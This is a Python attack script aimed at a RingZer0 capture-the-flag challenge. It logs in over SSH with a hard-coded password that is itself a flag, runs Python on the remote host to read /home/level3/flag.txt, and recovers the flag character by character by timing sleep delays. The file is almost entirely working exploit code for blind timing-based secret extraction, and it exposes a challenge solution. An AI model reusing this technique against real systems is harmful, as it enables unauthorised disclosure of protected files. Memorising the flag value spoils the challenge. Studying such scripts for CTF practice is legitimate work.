#!/usr/bin/env python3
import os
import string
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10220
USER = "level3"
PASSWORD = "FLAG-a78i8TFD60z3825292rJ9JK12gIyVI5P"
SLEEP_TRUE = 4.0
THRESHOLD = 2.2


def read_some(chan, timeout=0.4):
    end = time.time() + timeout
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.12
        time.sleep(0.025)
    return "".join(chunks)


def timed_expr(expr):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    read_some(chan, 1.0)
    chan.send("python3\n")
    read_some(chan, 0.8)
    code = """
import time
f=open('/home/level3/flag.txt').read().strip()
time.sleep(%r if (%s) else 0)
raise SystemExit
""" % (SLEEP_TRUE, expr)
    t0 = time.monotonic()
    chan.send(code + "\n")
    seen = ""
    deadline = time.monotonic() + SLEEP_TRUE + 6
    while time.monotonic() < deadline:
        seen += read_some(chan, 0.2)
        if "Command executed" in seen:
            break
    elapsed = time.monotonic() - t0
    chan.close()
    client.close()
    return elapsed, elapsed >= THRESHOLD


def main():
    nonce = os.environ.get("NONCE", "manual")
    print("NONCE=%s" % nonce, flush=True)
    checks = [
        (4, ["-", "z"]),
        (23, list(string.ascii_uppercase + string.ascii_lowercase + string.digits + "-_{}")),
        (26, list(string.ascii_uppercase + string.ascii_lowercase + string.digits + "-_{}")),
    ]
    for pos, chars in checks:
        print("POSITION=%d" % pos, flush=True)
        hits = []
        for ch in chars:
            elapsed, truth = timed_expr("len(f)>%d and f[%d]==%r" % (pos, pos, ch))
            if truth:
                hits.append(ch)
            if truth or ch in "{}-z":
                print("  CH=%r elapsed=%.2f truth=%s" % (ch, elapsed, truth), flush=True)
        print("  HITS=%s" % ",".join(hits), flush=True)


if __name__ == "__main__":
    main()
